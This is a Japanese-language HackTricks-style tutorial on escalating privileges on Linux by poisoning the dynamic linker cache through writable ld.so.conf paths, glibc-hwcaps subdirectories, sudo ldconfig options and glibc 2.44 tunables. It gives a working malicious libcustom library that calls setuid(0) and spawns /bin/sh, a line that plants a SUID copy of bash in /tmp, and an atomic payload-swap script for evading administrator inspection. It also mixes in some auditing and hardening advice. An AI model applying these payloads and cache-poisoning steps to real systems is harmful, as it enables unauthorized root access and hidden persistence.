# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>ld.so 権限昇格エクスプロイトの例

{{#include ../../banners/hacktricks-training.md}}

このページは、**`/etc/ld.so.conf` または `ldconfig` を通じてシステムリンカーのキャッシュを汚染することに特化した演習です**。ライブラリの欠落を利用した注入、書き込み可能な `RPATH`/`RUNPATH`、`LD_PRELOAD`、その他の一般的な SUID リンカー悪用については、[SUID共有ライブラリとリンカーの悪用](suid-shared-library-and-linker-abuse.md)を参照してください。

## <span class="translation-source-anchor" id="prepare-the-environment"></span>環境を準備する

以下のセクションでは、環境の準備に使用するファイルのコードを確認できます

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. 同じフォルダー内に、これらのファイルをマシン上で**作成**します
2. **ライブラリ**を**コンパイル**します: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. `libcustom.so` を `/usr/lib` に**コピー**し、キャッシュを更新します: `sudo cp libcustom.so /usr/lib && sudo ldconfig`（root 権限が必要）
4. **実行ファイル**を**コンパイル**します: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>環境を確認する

_libcustom.so_ が _/usr/lib_ から**読み込まれている**ことと、バイナリを**実行**できることを確認します。

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>調査に役立つコマンド

実際の標的を攻撃する際は、バイナリが必要とする**正確なライブラリ名**、ローダーが現在**どのように解決しているか**、そして稼働中のキャッシュを変更せずに書き込み可能な設定済みパスを確認してください。<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

`ldd` は**信頼できる**実行ファイルに対してのみ使用してください。実装によっては、または特殊な ELF インタープリターでは、攻撃者が制御するコードが実行される可能性があります。`objdump -p ./file | grep NEEDED` を使えば、直接依存関係を安全に一覧表示できます。信頼できる対象については、検出したインタープリターを `--list` を付けて実行すると、実際の解決結果を確認できます。その出力を `--inhibit-cache --list` の出力と比較します。差があれば、通常の検索パス規則ではなく `/etc/ld.so.cache` によってオブジェクトが選択されたことがわかります。<sup>[[1]](#references)[[4]](#references)</sup>

押さえておきたい注意点をいくつか紹介します:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` は通常**機能しません**。
  リダイレクトは現在のシェルによって実行されるためです。代わりに
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf`を使ってください。
- **SUID/特権付き**バイナリは**セキュア実行モード**で実行されます。このモードでは `LD_LIBRARY_PATH`
  は無視され、`LD_PRELOAD`には制限が適用されます（スラッシュを含む名前は
  無視され、標準ディレクトリにある setuid ビット付きライブラリのみが
  プリロードされる場合があります）。root が `ldconfig` を実行すると、
  `/etc/ld.so.conf` に記載されたディレクトリが `/etc/ld.so.cache` に取り込まれる可能性があるため、この設定ミスは
  特権プログラムにも影響し続けます。<sup>[[1]](#references)[[2]](#references)</sup>
- セキュア実行モードでは、`/etc/suid-debug` が存在しない限り `LD_DEBUG` も無視されます。そのため、特権実行時に出力を期待するのではなく、同等の非 SUID 実行からトレースを取得してください。<sup>[[1]](#references)</sup>
- glibc 2.33 以降では、動的ローダーは 
  `--list-diagnostics` も提供しており、ハイジャックが想定どおりに動作しない場合に、機械可読形式のローダー診断情報と
  組み込みの検索パス情報を出力します。<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>キャッシュと SONAME の制約

`ldconfig` は、設定済みディレクトリ内の任意のファイルをすべてキャッシュするわけではありません。ELF ヘッダーを調べ、`lib*.so*` または `ld-*.so*` に一致する名前を認識し、慣例に従った `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12` チェーンを前提とします。したがって、注入するオブジェクトは対象のアーキテクチャ／クラスに適合し、正確な`DT_NEEDED`名（通常はその`DT_SONAME`）と、被害対象が解決するすべてのシンボル／バージョンを備えている必要があります。<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

この例のような、対象専用のライブラリを優先してください。不完全なオブジェクトで一般的なSONAMEをシャドーイングすると、意図した特権対象が実行される前にそれを解決するすべてのプロセスが壊れる可能性があります。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>キャッシュされたパスへの永続化とアトミックスワップ

キャッシュには**ライブラリ名からパス名への**対応が記録され、共有オブジェクト自体は埋め込まれません。攻撃者が制御するパス名がキャッシュされた後は、同じパスにあるオブジェクトを置き換えるだけで、`ldconfig`を再実行しなくても、新たに起動するプロセスに影響します。これにより、便利なタイム・オブ・チェック／タイム・オブ・ユースの手法が可能になります。管理者がキャッシュを再構築または検査している間は有効なライブラリを公開し、その後、ペイロードをアトミックに名前変更して上書きします。既存のプロセスでは、すでにマッピングされたオブジェクトがそのまま使われます。<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

同様に、`ld.so.conf`から悪意のある行を削除しても、それだけではすでに書き込まれたエントリは無効になりません。管理者は信頼できないオブジェクトを削除し、所有者と書き込み権限を修正したうえで、キャッシュを再構築する必要があります。上記の`--inhibit-cache`による比較を使って、古いキャッシュエントリと、現在も有効な設定パスを区別してください。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>エクスプロイト

このシナリオでは、管理者がシステムの`/etc/ld.so.conf`に含まれる`/etc/ld.so.conf.d/`内のファイルに、脆弱なエントリを追加したとします。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

脆弱なフォルダーは _/home/ubuntu/lib_（書き込み可能な場所）です。\
**ダウンロードしてコンパイルする**以下のコードを、このパス内で実行します。

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

後で**root**（または別の特権アカウント）が脆弱なバイナリを実行することを想定している場合は、対話型シェルを起動する代わりに、通常は**root所有のアーティファクト**を残しておく方が適切です。例：

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

その後、特権での実行が行われたら、`/tmp/rootbash -p`を使用できます。

設定ミスのあるパス内に**悪意のあるlibcustomライブラリを作成した**ので、特権ユーザーが **`ldconfig`** を正常に実行して、デフォルトキャッシュを再構築する必要があります。再起動が有効なのは、ローカルの起動プロセスで実際にこの処理が実行される場合だけです。そうでなければ、管理者の操作を待つか、利用可能であれば安全でないsudoルールを使用してください。<sup>[[2]](#references)</sup>

これが起きたら、`sharedvuln`実行ファイルが`libcustom.so`ライブラリをどこから読み込んでいるか**再確認**してください。

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

ご覧のとおり、**`/home/ubuntu/lib`から読み込んでいます**。ユーザーが実行すると、シェルが起動します。

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> この例では特権を昇格していませんが、実行するコマンドを変更し、**rootまたは別の特権ユーザーが脆弱なバイナリを実行するのを待つ**ことで、特権を昇格できます。

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>最新の`glibc-hwcaps`によるシャドーイング

glibc 2.33以降、ローダーは`glibc-hwcaps/<level>/`の下にある最適化ライブラリを**すべてのライブラリ検索ディレクトリ**内で優先できます。そのため、`/home/ubuntu/lib`だけを確認しても不十分です。`/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/`のような、書き込み可能で互換性のあるサブディレクトリを`ldconfig`がインデックスに登録すると、ベースライブラリをシャドーイングできます。一方、他のCPUではベースオブジェクトが引き続き使用されます。また、別のCPUで検証が行われると見逃される可能性がある、アーキテクチャを選択的に狙う乗っ取りも可能になります。<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

glibcの最新のハードニング指針では、SONAMEの重複、デフォルト以外の検索場所、および`glibc-hwcaps`サブディレクトリ内のオブジェクトを避けることが推奨されています。監査では、設定されたディレクトリとその親パス構成要素について、所有者と書き込み可能性を再帰的に確認してください。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>その他の設定ミス—同じ脆弱性

前の例では、管理者が設定ファイル内にある非特権ユーザー用のディレクトリを **`/etc/ld.so.conf.d/`内に設定した**という設定ミスを作り出しました。\
ただし、同じ脆弱性につながる設定ミスはほかにもあります。読み込まれる**設定ファイル**への**書き込み権限**がある場合、書き込み可能な`/etc/ld.so.conf.d/`ディレクトリにファイルを作成できる場合、または`/etc/ld.so.conf`に書き込める場合、同じ脆弱性を設定して悪用できます。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>エクスプロイト2

**`ldconfig`に対するsudo権限があるとします**。`ldconfig`は位置引数でスキャン対象ディレクトリを受け取るため、キャッシュポイズニングの最も簡単な方法は、多くの場合、次のようにするだけです。<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

別の方法として、`-f`を指定すると、デフォルトのキャッシュ出力先を維持したまま別の設定ファイルを選択できます。位置引数のディレクトリはブロックされても`-f`は許可される場合や、複数のパスを注入する必要がある場合に有効です。<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

ここで、**前のエクスプロイト**で示したように、**悪意のあるライブラリを`/tmp`内に作成します**。\
最後に、パスを読み込ませて、バイナリがどこからライブラリを読み込んでいるかを確認します。

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**ご覧のとおり、`ldconfig`に対するsudo権限があれば、同じ脆弱性を悪用できます。** sudoルールに制限がある場合、そのオプションの詳細が評価時に重要になります。`-f`は別の設定ファイルを選択しますが、`/etc/ld.so.cache`は引き続き再構築されます。`-C`はキャッシュの出力先を別の場所に変更し、`-N`はキャッシュの再構築を抑止します。また、`-X`はリンクの更新を抑止しますが、**`-N`と併用しない限り、キャッシュは引き続き再構築されます**。`-n`は`-N`を含意するため、指定されたディレクトリ内のリンクは更新できますが、キャッシュポイズニングはできません。`-r`は別のルートディレクトリ配下で動作し、通常はホストのキャッシュを変更しません。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44：ビルド済みキャッシュのインストール

glibc 2.44では`ldconfig --install SOURCE`が追加されました。これはビルド済みキャッシュを選択されたキャッシュ出力先へアトミックにコピーします（`-C`または`-r`で変更しない限り、ホストの`/etc/ld.so.cache`）。これにより、sudoersルールや特権ラッパーにとって、さらに危険な引数が加わります。攻撃者は**特権なしで**有効なキャッシュを作成し、許可された`--install`の呼び出しを使ってシステムキャッシュを置き換えられます。インストール処理ではキャッシュのマジック値は検証されますが、信頼できる設定からエントリーを再生成することはありません。<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

キャッシュに含まれるのはライブラリのバイト列ではなく**パス名**です。そのため、被害者が起動する際に`/tmp/libcustom.so`が存在し、互換性を保っている必要があります。`-f`、位置引数のディレクトリ、または`-t`を単に拒否するフィルターでは、glibc 2.44では不十分です。`--install`/`-I`も拒否するか、できれば`ldconfig`への権限委譲自体を避けてください。<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44：キャッシュに保存されるシステム全体のチューナブル設定

glibc 2.44以降、`ldconfig`は`/etc/tunables.conf`も解析し、その設定を`/etc/ld.so.cache`の拡張領域に保存します。このファイルでは`include`ディレクティブと、プロセス単位のフィルターを指定できます。プレフィックスで適用範囲を制御します。`@`/`onlysecure`は`AT_SECURE`プロセスのみを対象とし、`$`/`nonsecure`はそれらを除外し、`*`/`anysecure`は両方を対象とします。**プレフィックスのないエントリーは、デフォルトで非セキュアなプロセスに適用されます**] そのため、攻撃者がsetuid、setgid、またはケイパビリティによって権限昇格したプログラムに影響を与えるには、明示的に`@`または`*`を使用する必要があります。これにより、監査の対象範囲はライブラリディレクトリの外にも広がります。書き込み可能なチューナブル設定ファイルやそのインクルード先のファイルは、特権によるキャッシュ再構築後に起動するプログラムに影響を与える可能性があります。<sup>[[7]](#references)[[9]](#references)</sup>

同じリリースでは`ldconfig -t TUNCONF`も追加されました。これは別のチューナブル設定ファイルを選択しますが、ほかのオプションで変更しない限り、通常のキャッシュに引き続き書き込みます。したがって、`-f`のみをブロックしようとするラッパーやsudoルールでは、`-t`、任意の位置引数ディレクトリ、`--install`、およびキャッシュ出力の操作も拒否する必要があります。<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>ターゲットを選択するチューナブル値

`[proc:PATTERN]`フィルターは、実行ファイルの完全な`/proc/self/exe`パス（`PATTERN`が`/`で始まる場合）またはベース名が一致した場合にのみ、以下のエントリーを適用します。フィルターは、次のフィルター、`[]`、ファイルの終端、またはインクルードファイルの境界で終了します。これにより、改変された動作を特権を持つ特定の被害対象だけに限定できるため、汚染されたキャッシュが目立ちにくくなります。<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

`-`/`nonoverridable`接頭辞は、`GLIBC_TUNABLES`によるキャッシュ値の上書きを防ぎます。`+`/`overridable`は通常の上書き動作に戻します。`AT_SECURE`プロセスでは、いずれにせよ環境変数は完全に無視されます。このファイル形式はバージョン固有のものとして扱ってください。glibcプロジェクトは安定したインターフェースとして保証していません。特定の効果を試みる前に、`"$interp" --list-tunables`でサポートされる名前と値を列挙してください。<sup>[[7]](#references)[[9]](#references)</sup>

これは自動的に任意のコード実行を意味するものではありません。これは特権を利用した**ローダー動作の操作**手段です。glibcは、システム全体の値によって、個々のチューナブル値に対するセキュリティ審査なしに、setuid/setgidプログラムへセキュリティ上重要なチューナブル値が適用される可能性があると明示的に警告しています。汎用的なペイロードを想定するのではなく、ターゲット固有のアロケーターの変更、CPUのハードニング変更、またはサービス拒否状態を探してください。<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ld.so(8) - Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [動的リンカーのハードニング - GNU Cライブラリ](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Linuxマニュアルページ](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf（GNUバイナリユーティリティ）](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [動的リンカーの診断（GNU Cライブラリ）](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [システム全体のチューナブル値（GNU Cライブラリ 2.44）](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [システム全体のチューナブル値を追加：ldconfig部分（パッチ v6 1/4）](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [GNU Cライブラリ バージョン2.44が利用可能になりました](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc 2.44 ldconfigのソースコード](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
